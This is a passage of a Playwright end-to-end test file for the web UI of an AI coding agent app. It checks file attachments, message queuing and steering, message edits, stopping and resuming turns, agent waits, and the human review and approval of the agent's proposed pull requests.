  await expect(attached).toHaveAttribute('data-state', 'uploaded');
  await expect(box).toHaveValue('Summarise this');

  await page.request.post('/_mock/fail-next-upload');
  await handFile(page, 'drop', 'other.pdf', 'application/pdf', PDF);
  await expect(attached.filter({ hasText: 'other.pdf' })).toHaveAttribute('data-state', 'failed');
  await page.getByRole('button', { name: 'Remove other.pdf' }).click();
  await expect(attached).toHaveCount(1);
  await expect(box).toHaveValue('Summarise this');

  await send.click();
  await expect(userMessages(page).filter({ hasText: 'Summarise this' }).getByTestId('file-chip')).toHaveText(/report\.pdf/);
});

test('a file sent while a turn runs shows in the queue, and steered in, in the chat', async ({ page }) => {
  await createSession(page, 'Steer me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.getByTestId('file-picker').setInputFiles({ name: 'spec.pdf', mimeType: 'application/pdf', buffer: PDF });
  await expect(page.getByTestId('attached-file')).toHaveAttribute('data-state', 'uploaded');
  await page.getByRole('button', { name: 'Send' }).click();
  const queued = page.getByTestId('queued-message');
  await expect(queued.getByTestId('file-chip')).toHaveText(/spec\.pdf/);
  await queued.getByRole('button', { name: 'Steer' }).click();
  await expect(page.getByTestId('queued-messages')).toBeHidden();
  const steered = userMessages(page).and(page.locator('[data-steering="true"]'));
  await expect(steered.getByTestId('file-chip')).toHaveText(/spec\.pdf/);
});

test('a queued message with a file comes back to edit with its file', async ({ page }) => {
  await createSession(page, 'Edit my queue in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await page.getByTestId('file-picker').setInputFiles({ name: 'spec.pdf', mimeType: 'application/pdf', buffer: PDF });
  await expect(page.getByTestId('attached-file')).toHaveAttribute('data-state', 'uploaded');
  await box.fill('Read this sepc');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page.getByTestId('queued-message').getByTestId('file-chip')).toHaveText(/spec\.pdf/);

  await page.getByTestId('queued-message').getByRole('button', { name: 'Edit' }).click();
  await expect(page.getByTestId('queued-messages')).toBeHidden();
  await expect(box).toHaveValue('Read this sepc');
  await expect(page.getByTestId('attached-file')).toHaveAttribute('data-state', 'uploaded');
  await box.fill('Read this spec');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page.getByTestId('queued-message').getByTestId('file-chip')).toHaveText(/spec\.pdf/);
  await expect(page.getByTestId('queued-message')).toContainText('Read this spec');
});

test('an image the browser cannot prepare is attached as a file', async ({ page }) => {
  await createSession(page, 'Read my documents in sloppod');
  await finishTurn(page);
  await page.getByTestId('file-picker').setInputFiles({ name: 'scan.tiff', mimeType: 'image/tiff', buffer: Buffer.from('not really a tiff') });
  await expect(page.getByTestId('attached-file')).toHaveAttribute('data-state', 'uploaded');
  await expect(page.getByTestId('attached-file')).toContainText('scan.tiff');
  await expect(page.getByTestId('attachment')).toHaveCount(0);
});

test("a new session's first message can be files alone", async ({ page }) => {
  await page.goto('/new');
  await page.getByTestId('file-picker').setInputFiles({ name: 'brief.pdf', mimeType: 'application/pdf', buffer: PDF });
  await expect(page.getByTestId('attached-file')).toHaveAttribute('data-state', 'uploaded');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  // Shown as soon as it's queued, while the agent starts, and named for the file until the agent names it.
  await expect(userMessages(page).getByTestId('file-chip')).toHaveText(/brief\.pdf/);
  await expect(page.getByTestId('session-title')).toHaveText('brief.pdf');
  await page.reload();
  await expect(userMessages(page).getByTestId('file-chip')).toHaveText(/brief\.pdf/);
});

test('steers a queued message into the running turn', async ({ page }) => {
  await createSession(page, 'Steer me in sloppod');
  await expect(permissionCard(page)).toBeVisible();

  // Sending during a turn queues the message; Steer moves it into the turn.
  const steer = 'Use 250 ms as the base delay';
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(steer);
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(box).toHaveValue('');
  const queued = page.getByTestId('queued-message').filter({ hasText: steer });
  await expect(queued).toBeVisible();
  await expect(userMessages(page).filter({ hasText: steer })).toHaveCount(0);
  await queued.getByRole('button', { name: 'Steer' }).click();
  await expect(page.getByTestId('queued-messages')).toBeHidden();
  await expect(userMessages(page).filter({ hasText: steer })).toHaveCount(1);
  await expect(userMessages(page).filter({ hasText: steer })).toHaveAttribute('data-steering', 'true');

  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(agentMessages(page).filter({ hasText: `Got your message mid-turn: “${steer}”` })).toBeVisible();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();

  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
});

test('a steer the agent has not taken yet shows as waiting for it, also after a reload', async ({ page }) => {
  const sessionId = await createSession(page, 'Steer me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.request.post(`/_mock/hold-steers?session=${sessionId}`);

  const steer = 'Stop and use the other approach';
  await page.getByRole('textbox', { name: 'Prompt' }).fill(steer);
  await page.getByRole('button', { name: 'Send' }).click();
  await page.getByTestId('queued-message').filter({ hasText: steer }).getByRole('button', { name: 'Steer' }).click();

  // Out of the queue and not in the chat yet, but not gone: it waits for the agent, where the user can see it.
  const steering = page.getByTestId('steering-message').filter({ hasText: steer });
  await expect(steering).toBeVisible();
  await expect(steering).toContainText('waiting for the agent');
  await expect(page.getByTestId('queued-messages')).toBeHidden();
  await expect(userMessages(page).filter({ hasText: steer })).toHaveCount(0);
  await page.reload();
  await expect(steering).toBeVisible();

  await page.request.post(`/_mock/take-steers?session=${sessionId}`);
  await expect(page.getByTestId('steering-messages')).toBeHidden();
  await expect(userMessages(page).filter({ hasText: steer })).toHaveCount(1);
});

test('takes queued messages back to edit or remove', async ({ page }) => {
  await createSession(page, 'Edit my queue in sloppod');
  await expect(permissionCard(page)).toBeVisible();

  const box = page.getByRole('textbox', { name: 'Prompt' });
  for (const message of ['Drop this one', 'Fix this one']) {
    await box.fill(message);
    await page.getByRole('button', { name: 'Send' }).click();
    await expect(page.getByTestId('queued-message').filter({ hasText: message })).toBeVisible();
  }

  // Up arrow in the empty box takes the last one back for editing.
  await box.press('ArrowUp');
  await expect(box).toHaveValue('Fix this one');
  await expect(page.getByTestId('queued-message')).toHaveCount(1);
  await page.getByTestId('queued-message').getByRole('button', { name: 'Remove' }).click();
  await expect(page.getByTestId('queued-messages')).toBeHidden();

  await box.fill('Fixed this one');
  await page.getByRole('button', { name: 'Send' }).click();
  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(userMessages(page).filter({ hasText: 'Fixed this one' })).toHaveCount(1);
  await expect(userMessages(page).filter({ hasText: /Drop this one|Fix this one$/ })).toHaveCount(0);
});

test('a message taken back is not sent again when the connection drops before the answer', async ({ page }) => {
  await createSession(page, 'Edit my queue in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Take me back');
  await page.getByRole('button', { name: 'Send' }).click();
  const queued = page.getByTestId('queued-message').filter({ hasText: 'Take me back' });
  await expect(queued).toBeVisible();

  await page.request.post('/_mock/drop-next-remove');
  await queued.getByRole('button', { name: 'Edit', exact: true }).click();
  await expect(box).toHaveValue('Take me back');
  await expect(page.getByTestId('reconnecting')).toBeHidden();
  await expect(page.getByTestId('queued-messages')).toBeHidden();

  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(userMessages(page).filter({ hasText: 'Take me back' })).toHaveCount(0);
});

test("a session from before repositories were tracked can be opened to the user's other sessions", async ({ page }) => {
  const id = await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const verify = (await sessionDetails(page)).getByRole('button', { name: 'Let other sessions read this one' });
  // A new session has nothing to verify.
  await expect(page.getByTestId('sidebar-actions')).toBeVisible();
  await expect(verify).toHaveCount(0);

  await page.request.post(`/_mock/unverify-history?session=${id}`);
  await page.reload();
  await (await sessionDetails(page)).getByRole('button', { name: 'Let other sessions read this one' }).click();
  // It says what's being agreed to, and declining changes nothing.
  const dialog = page.getByRole('dialog');
  await expect(dialog).toContainText('search and read its history, including anything pasted or read in it');
  await dialog.getByRole('button', { name: 'Cancel' }).click();
  await verify.click();
  await page.getByRole('dialog').getByRole('button', { name: 'Let them read it' }).click();

  // Once done, the action is gone.
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(verify).toHaveCount(0);
});

test('the sidebar lists what the agent waits for, and the user can end a wait', async ({ page }) => {
  const id = await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const panel = await sessionDetails(page);
  await expect(panel.getByTestId('session-waits')).toHaveCount(0);

  const until = new Date(Date.now() + 3 * 86_400_000).toISOString();
  await page.request.post(`/_mock/wait?session=${id}`, {
    data: {
      reason: 'The deploy workflow on main to finish',
      until,
      events: [{ event: 'workflow_run', repo: 'bo0tzz/sloppod', filter: "payload.action == 'completed'" }],
      wakes: 2,
    },
  });
  await page.request.post(`/_mock/wait?session=${id}`, {
    data: {
      reason: 'Check back on the release',
      until: new Date(Date.now() + 86_400_000).toISOString(),
      check: {
        every_secs: 3600,
        config: { repo: 'o/r' },
        next_at: new Date(Date.now() + 3_600_000).toISOString(),
        failures: 1,
        runs: [
          { at: new Date(Date.now() - 60_000).toISOString(), wake: false, error: 'it took longer than 10s' },
          { at: new Date(Date.now() - 3_660_000).toISOString(), wake: false, note: 'still v1.2.0' },
        ],
      },
    },
  });
  const waits = panel.getByTestId('wait');
  await expect(waits).toHaveCount(2);
  // The soonest timer first.
  await expect(waits.first().getByTestId('wait-reason')).toHaveText('Check back on the release');
  await expect(waits.first().getByTestId('wait-until')).toContainText('or until');
  const check = waits.first().getByTestId('wait-check');
  await expect(check).toContainText('Its check, every 1 hour, next');
  await expect(check).toContainText('1 failed in a row');
  await expect(check.getByTestId('wait-check-runs').locator('li')).toHaveText([/failed: it took longer than 10s/, /not yet: still v1\.2\.0/]);
  await expect(waits.filter({ hasText: 'The deploy workflow on main to finish' }).getByTestId('wait-check')).toHaveCount(0);
  const deploy = waits.filter({ hasText: 'The deploy workflow on main to finish' });
  await expect(deploy.getByTestId('wait-events')).toContainText("workflow_run on bo0tzz/sloppod where payload.action == 'completed'");
  await expect(deploy.getByTestId('wait-until')).toContainText('or until');
  await expect(deploy.getByTestId('wait-until')).toHaveAttribute('datetime', until);
  await expect(panel.getByTestId('condition-wakes')).toHaveText('Waits have woken it 2 times.');

  await deploy.getByRole('button', { name: 'End' }).click();
  await expect(waits).toHaveCount(1);
  const listed = await (await page.request.get(`/api/v1/sessions/${id}/waits`)).json();
  expect(listed.map((w: { reason: string }) => w.reason)).toEqual(['Check back on the release']);
  await page.reload();
  await expect((await sessionDetails(page)).getByTestId('wait')).toHaveCount(1);
});

test('a queued message with more than text can be removed but not edited', async ({ page }) => {
  const sessionId = await createSession(page, 'Edit my queue in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.request.post(`/_mock/queue-image?session=${sessionId}`);
  const queued = page.getByTestId('queued-message');
  await expect(queued).toHaveCount(1);
  await expect(queued.getByRole('button', { name: 'Edit', exact: true })).toHaveCount(0);
  await page.getByRole('textbox', { name: 'Prompt' }).press('ArrowUp');
  await expect(queued).toHaveCount(1);
  await queued.getByRole('button', { name: 'Remove' }).click();
  await expect(page.getByTestId('queued-messages')).toBeHidden();
});

test('runs a queued message as the next turn', async ({ page }) => {
  await createSession(page, 'Queue behind me in sloppod');
  await expect(permissionCard(page)).toBeVisible();

  const next = 'Then ask me something';
  await page.getByRole('textbox', { name: 'Prompt' }).fill(next);
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(page.getByTestId('queued-message').filter({ hasText: next })).toBeVisible();

  // Survives a reload while it waits.
  await page.reload();
  await expect(page.getByTestId('queued-message').filter({ hasText: next })).toBeVisible();

  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
  await expect(page.getByTestId('queued-messages')).toBeHidden();
  await expect(userMessages(page).filter({ hasText: next })).not.toHaveAttribute('data-steering');
  await expect(page.getByTestId('question-card')).toBeVisible();
});

test('typing goes to the message box unless something else is focused or selected', async ({ page }) => {
  await createSession(page, 'Type at me in sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  const message = agentMessages(page).filter({ hasText: FINAL });

  await message.click();
  await expect(box).not.toBeFocused();
  await page.keyboard.type('hi there');
  await expect(box).toBeFocused();
  await expect(box).toHaveValue('hi there');

  await box.fill('');
  await message.dblclick();
  await page.keyboard.type('x');
  await expect(box).toHaveValue('');

  await page.getByRole('button', { name: 'Proposals' }).focus();
  await page.keyboard.type('y');
  await expect(box).toHaveValue('');
});

test('stops a running turn', async ({ page }) => {
  await createSession(page, 'Stop me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(permissionCard(page)).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(page.getByTestId('tool-call').filter({ hasText: 'Edit ui/src/lib/acp/connection.ts' })).toHaveAttribute(
    'data-status',
    'failed',
  );
});


test('a stopped turn resumed while reconnecting carries on once', async ({ page }) => {
  await createSession(page, 'Stop me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');

  await page.request.post('/_mock/drop?for=8000');
  await expect(page.getByTestId('composer-hint')).toHaveText("Reconnecting… messages send once it's back.");
  const resume = page.getByTestId('resume-turn');
  await resume.click();
  await expect(page.getByTestId('unsent-message')).toContainText('Carry on where you left off.');
  // Waiting to be sent counts as sent: there's no second Resume to click meanwhile.
  await expect(resume).toHaveCount(0, { timeout: 1000 });
  // After an 8 s outage the reconnect's backoff can take a while.
  await expect(userMessages(page).filter({ hasText: 'Carry on where you left off.' })).toHaveCount(1, { timeout: 30_000 });
  await expect(resume).toHaveCount(0);
});

test('a stopped turn is resumed with one click', async ({ page }) => {
  await createSession(page, 'Stop me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');

  // The stop is marked, with a way on.
  const resume = page.getByTestId('resume-turn');
  await expect(page.getByTestId('notice').filter({ hasText: 'Stopped' })).toBeVisible();
  await expect(resume).toBeVisible();
  await resume.click();
  await expect(userMessages(page).filter({ hasText: 'Carry on where you left off.' })).toBeVisible();
  // Once anything was sent after it, the marker has done its job.
  await expect(resume).toHaveCount(0);
  await expect(page.getByTestId('notice').filter({ hasText: 'Stopped' })).toBeVisible();
});

/** Starts editing the user's latest message (#47), from its Edit button. */
async function startEditing(page: Page) {
  const latest = userMessages(page).last();
  await latest.hover();
  await latest.getByRole('button', { name: 'Edit message' }).click();
  await expect(page.getByTestId('editing-message')).toBeVisible();
}

test('edits the last message, with the earlier version and its reply folded under it', async ({ page }) => {
  await createSession(page, 'Think between tools');
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('a draft');
  await startEditing(page);
  await expect(box).toHaveValue('Think between tools');
  await box.fill('Think between tools, then answer again');
  await page.getByRole('button', { name: 'Send edit' }).click();
  await expect(page.getByTestId('editing-message')).toBeHidden();
  // The draft from before the edit is back once it's sent.
  await expect(box).toHaveValue('a draft');

  const edited = userMessages(page).filter({ hasText: 'Think between tools, then answer again' });
  await expect(edited).toHaveAttribute('data-edited', 'true');
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  // The earlier version and the reply to it are folded away: one message of the user's and one answer show.
  await expect(userMessages(page)).toHaveCount(1);
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toHaveCount(1);

  const marker = edited.getByTestId('message-edited');
  await marker.click();
  const earlier = page.getByTestId('earlier-versions');
  await expect(earlier.getByTestId('message-user')).toContainText('Think between tools');
  await expect(earlier.getByTestId('message-agent').filter({ hasText: 'Here is the answer.' })).toBeVisible();
  await expect(marker).toHaveAttribute('aria-expanded', 'true');
  // The earlier version can't be edited, only the latest.
  await expect(earlier.getByRole('button', { name: 'Edit message' })).toHaveCount(0);
  await marker.click();
  await expect(earlier).toBeHidden();

  // An edit of the edit folds both earlier versions under the latest.
  await startEditing(page);
  await box.fill('Think between tools, third time');
  await page.getByRole('button', { name: 'Send edit' }).click();
  await expect(userMessages(page)).toHaveCount(1);
  await userMessages(page).getByTestId('message-edited').click();
  await expect(page.getByTestId('earlier-versions').getByTestId('message-user')).toHaveCount(2);
});


test('a card the user acts on stays in the chat when the turn that made it is folded under an edit', async ({ page }) => {
  await createSession(page, 'Highlight: Re-run the nightly job');
  await expect(page.getByTestId('highlight-card')).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await startEditing(page);
  // An edit is text alone: nothing to attach while editing.
  await expect(page.getByRole('button', { name: 'Attach files' })).toHaveCount(0);
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Think between tools');
  await page.getByRole('button', { name: 'Send edit' }).click();
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toBeVisible();
  await expect(page.getByRole('button', { name: 'Attach files' })).toBeVisible();
  await expect(userMessages(page)).toHaveCount(1);
  await expect(page.getByTestId('highlight-card')).toHaveCount(1);
  await expect(page.getByTestId('highlight-card')).toBeVisible();
});

test('an edit of a message whose reply is running stops the reply first', async ({ page }) => {
  await createSession(page, 'Stop me in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  await startEditing(page);
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Think between tools');
  await page.getByRole('button', { name: 'Send edit' }).click();
  await expect(permissionCard(page)).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  // The stopped reply, its Stopped marker with it, is folded under the edit.
  await expect(page.getByTestId('notice').filter({ hasText: 'Stopped' })).toHaveCount(0);
  await userMessages(page).getByTestId('message-edited').click();
  await expect(page.getByTestId('earlier-versions').getByTestId('notice').filter({ hasText: 'Stopped' })).toBeVisible();
});

test('a message is not offered for editing once a notice came after it, and an edit it overtook is refused', async ({ page }) => {
  await createSession(page, 'Think between tools');
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await startEditing(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Think between tools, please');

  // News arrives while the user edits: the agent may have acted on it, so the edit no longer applies.
  await page.request.post('/_mock/notice?text=sloppod: your pull request merged');
  await expect(userMessages(page).filter({ hasText: 'Think between tools' }).getByRole('button', { name: 'Edit message' })).toHaveCount(0);
  await page.getByRole('button', { name: 'Send edit' }).click();
  await expect(page.getByText("Couldn't edit the message")).toBeVisible();
  // Nothing is lost: the edit is back in the box, still as an edit, for the user to send as a message or give up.
  await expect(box).toHaveValue('Think between tools, please');
  await expect(page.getByTestId('editing-message')).toBeVisible();
  await page.getByTestId('editing-message').getByRole('button', { name: 'Cancel' }).click();
  await expect(box).toHaveValue('');
  await expect(page.getByRole('button', { name: 'Edit message' })).toHaveCount(0);
});

test('Esc stops a running turn, unless it closes a dialog first', async ({ page }) => {
  await createSession(page, 'Stop me with Esc in sloppod');
  await expect(permissionCard(page)).toBeVisible();

  await page.getByRole('button', { name: 'Proposals' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(dialog).toBeHidden();
  await expect(permissionCard(page)).toBeVisible();

  await page.getByRole('textbox', { name: 'Prompt' }).focus();
  await page.keyboard.press('Escape');
  await expect(permissionCard(page)).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(page.getByRole('button', { name: 'Stop' })).toBeHidden();
});

test('a proposal made while the session view is loading shows without a reload', async ({ page }) => {
  await createSession(page, 'Give me a long answer');
  await expect(agentMessages(page).filter({ hasText: 'The end.' })).toBeVisible();
  await expect(page.getByTestId('proposal-card')).toBeHidden();

  // The proposal is made after the reloaded page's REST fetch and before its socket subscribes (#423).
  await page.request.post('/_mock/propose-on-load');
  await page.reload();
  await expect(page.getByTestId('proposal-card')).toBeVisible();
});

test('approves a proposal with an edited title', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);

  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-status', 'pending');
  await card.getByRole('button', { name: 'Review' }).click();

  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-title')).toHaveText('Reconnect the ACP socket with exponential backoff');
  await expect(detail).toContainText('Back off exponentially when reconnecting');
  await expect(detail.getByTestId('diff')).toHaveCount(2);
  await expect(detail.getByTestId('diff').first()).toContainText('MAX_BACKOFF_MS');

  // The agent asked for auto-merge; the reviewer turns it off.
  await expect(detail.getByTestId('proposal-auto-merge')).toBeVisible();
  await page.getByRole('checkbox', { name: 'Merge when checks pass' }).click();
  await page.getByRole('button', { name: 'Edit', exact: true }).click();
  await page.getByRole('textbox', { name: 'Title' }).fill('Back off when reconnecting the ACP socket');
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();

  await expect(detail).toBeHidden();
  await expect(page.getByTestId('proposal-card')).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText(/github\.com\/bo0tzz\/sloppod\/pull\/\d+/);
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const pr = proposals.find((p) => p.kind === 'github.pr.create');
  expect(pr?.payload.title).toBe('Back off when reconnecting the ACP socket');
  expect(pr?.payload.auto_merge).toBe(false);
});

test('a draft pull request is not offered auto-merge, even when the agent asked for it', async ({ page }) => {
  const id = await createSession(page, 'Propose a draft PR for sloppod');
  await finishTurn(page);

  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-title')).toBeVisible();
  await expect(page.getByRole('checkbox', { name: 'Merge when checks pass' })).toHaveCount(0);
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();

  await expect(detail).toBeHidden();
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  expect(proposals.find((p) => p.kind === 'github.pr.create')?.payload.auto_merge).toBe(false);
});

test('Esc in the review modal undoes one step, and unsaved edits are asked about', async ({ page }) => {
  await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const card = page.getByTestId('proposal-card');
  const detail = page.getByTestId('proposal-detail');
  const confirm = page.getByRole('dialog').filter({ hasText: 'Discard your edits?' });
  await card.getByRole('button', { name: 'Review' }).click();
  await expect(detail.getByTestId('proposal-title')).toBeVisible();

  // Reject… focuses the reason; Esc goes back to the decision buttons, not out of the modal.
  await page.getByRole('button', { name: 'Reject…' }).click();
  const reason = page.getByRole('textbox', { name: 'Reason (optional)' });
  await expect(reason).toBeFocused();
  await page.keyboard.press('Escape');
  await expect(reason).toBeHidden();
  await expect(page.getByRole('button', { name: 'Reject…' })).toBeFocused();
  await expect(detail).toBeVisible();

  // With edits, Esc asks before leaving editing; keeping them stays put.
  await page.getByRole('button', { name: 'Edit', exact: true }).click();
  const title = page.getByRole('textbox', { name: 'Title' });
  await title.fill('Back off when reconnecting');
  await page.keyboard.press('Escape');
  await expect(confirm).toBeVisible();
  await confirm.getByRole('button', { name: 'Cancel' }).click();
  await expect(title).toHaveValue('Back off when reconnecting');

  // ✕ asks too.
  await page.getByRole('dialog').filter({ has: detail }).getByRole('button', { name: 'Close' }).first().click();
  await expect(confirm).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(confirm).toBeHidden();
  await expect(title).toHaveValue('Back off when reconnecting');

  // Focus is back on ✕, whose tooltip (@immich/ui 0.96) takes the next Esc for itself; go on from the title.
  await title.focus();
  // Discarding leaves editing; then Esc closes the modal.
  await page.keyboard.press('Escape');
  await confirm.getByRole('button', { name: 'Discard edits' }).click();
  await expect(title).toBeHidden();
  await expect(detail.getByTestId('proposal-title')).toHaveText('Reconnect the ACP socket with exponential backoff');
  await page.keyboard.press('Escape');
  await expect(detail).toBeHidden();

  // Without edits, editing is left and the modal closed without asking.
  await card.getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: 'Edit', exact: true }).click();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('textbox', { name: 'Title' })).toBeHidden();
  await page.keyboard.press('Escape');
  await expect(detail).toBeHidden();
  await expect(confirm).toHaveCount(0);
});

test('a proposal made with the user\'s own GitHub token says so', async ({ page }) => {
  // As the runtime reports a proposal on a repository the session acts on with the user's token (ADR 29).
  await page.route('**/api/v1/proposals?*', async (route) => {
    const response = await route.fetch();
    const proposals: Proposal[] = await response.json();
    await route.fulfill({ response, json: proposals.map((p) => ({ ...p, payload: { ...p.payload, as: 'bo0tzz' } })) });
  });
  await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  await page.reload();

  const card = page.getByTestId('proposal-card');
  await expect(card.getByTestId('proposal-acts-as')).toHaveText('as bo0tzz');
  await card.getByRole('button', { name: 'Review' }).click();
  await expect(page.getByTestId('proposal-detail').getByTestId('proposal-acts-as')).toHaveText('Acts as bo0tzz');
});

test('a proposal that reached the user without its review says so, and why', async ({ page }) => {
  // As the runtime reports a proposal whose reviewer couldn't run.
  const why = 'the reviewer couldn\'t run: the ChatGPT login "main" was refused (Authentication required), and no other ChatGPT login was left to try';
  await page.route('**/api/v1/proposals?*', async (route) => {
    const response = await route.fetch();
    const proposals: Proposal[] = await response.json();
    await route.fulfill({ response, json: proposals.map((p) => ({ ...p, unreviewed: why })) });
  });
  await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  await page.reload();

  const card = page.getByTestId('proposal-card');
  await expect(card.getByTestId('proposal-unreviewed-badge')).toHaveText('Unreviewed');
  await expect(card.getByTestId('proposal-unreviewed')).toHaveText(`Not reviewed: ${why}`);
});

test('a proposal held off while it is carried out says why, and until when', async ({ page }) => {
  const id = await quietSession(page, 'a merge waiting on a push');
  const until = new Date(Date.now() + 15 * 60_000).toISOString();
  const note = 'Waiting to set it to merge: a push to `sloppod/x` from the last few minutes may still be landing on its proposed commit.';
  const proposal = await mockProposal(page, {
    session: id,
    kind: 'github.pr.merge',
    status: 'approved',
    payload: { repo: 'bo0tzz/sloppod', number: 7, title: 'Settle', head: 'sloppod/x', head_sha: 'abcdef1234', base: 'main' },
  });
  await page.goto(`/sessions/${id}`);
  const card = page.getByTestId('proposal-card');
  const working = card.getByTestId('proposal-working');
  await expect(working).toHaveText('Carrying it out…');

  // Held off while the page is open: the update says why, and until about when.
  await page.request.post('/_mock/progress', { data: { id: proposal.id, note, until } });
  await expect(card.getByTestId('proposal-progress')).toHaveText(note);
  await expect(working).toContainText('Waiting, until about');
  await expect(working.locator('time')).toHaveAttribute('datetime', until);

  // Carried out, it leaves the session's open proposals, and what it waited on with it.
  await page.request.post('/_mock/carried', { data: { id: proposal.id, status: 'executed', result: { message: 'Set to merge.' } } });
  await expect(card).toBeHidden();
  await expect(page.getByTestId('proposal-progress')).toBeHidden();
});

test('approves a stack of pull requests', async ({ page }) => {
  await createSession(page, 'Propose a stack for sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toContainText('2 pull requests, from “Back off when reconnecting”');
  await card.getByRole('button', { name: 'Review' }).click();

  const layers = page.getByTestId('stack-layer');
  await expect(layers).toHaveCount(2);
  await expect(layers.first()).toContainText('1. Back off when reconnecting');
  await expect(layers.last()).toContainText('2. Show the reconnect countdown');
  await expect(layers.last()).toContainText(/-ui → sloppod\/[0-9a-f]+-backoff/);
  // Layers start folded, so a long stack stays readable.
  await expect(layers.last().getByTestId('diff')).toBeHidden();
  await layers.last().getByText('2. Show the reconnect countdown').click();
  await expect(layers.last().getByTestId('diff')).toContainText('Reconnecting in {seconds} s');
  await layers.last().getByRole('heading', { name: /^Changes/ }).click();
  await expect(layers.last().getByTestId('diff')).toBeHidden();

  await layers.first().getByText('1. Back off when reconnecting').click();
  await page.getByRole('checkbox', { name: 'Merge when checks pass' }).click();
  await page.getByRole('button', { name: 'Open 2 PRs', exact: true }).click();
  await expect(page.getByTestId('system-notice')).toContainText('as stack #7. The stack merges once its required checks pass.');
});

test("a proposal shows at once, and only its changes wait for the detail", async ({ page }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  await page.request.post('/_mock/slow-proposals?ms=2500');
  try {
    await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
    const dialog = page.getByRole('dialog');
    // The title and description from the list, straight away, with no spinner over them.
    await expect(dialog.getByTestId('proposal-title')).toHaveText('Reconnect the ACP socket with exponential backoff', {
      timeout: 1000,
    });
    await expect(dialog.getByTestId('proposal-status')).toBeVisible({ timeout: 1000 });
    // Only where the changes go says they're coming, and approving waits for them.
    await expect(dialog.getByTestId('proposal-changes-loading')).toBeVisible();
    await expect(dialog.getByRole('button', { name: 'Open PR', exact: true })).toBeDisabled();
    await expect(dialog.getByTestId('changes')).toBeVisible({ timeout: 10_000 });
    await expect(dialog.getByTestId('proposal-changes-loading')).toHaveCount(0);
    await expect(dialog.getByRole('button', { name: 'Open PR', exact: true })).toBeEnabled();
  } finally {
    await page.request.post('/_mock/slow-proposals?ms=0');
  }
});

test('shows the review a proposal went through on request', async ({ page }) => {
  const id = await createSession(page, 'Propose a reviewed PR for sloppod');
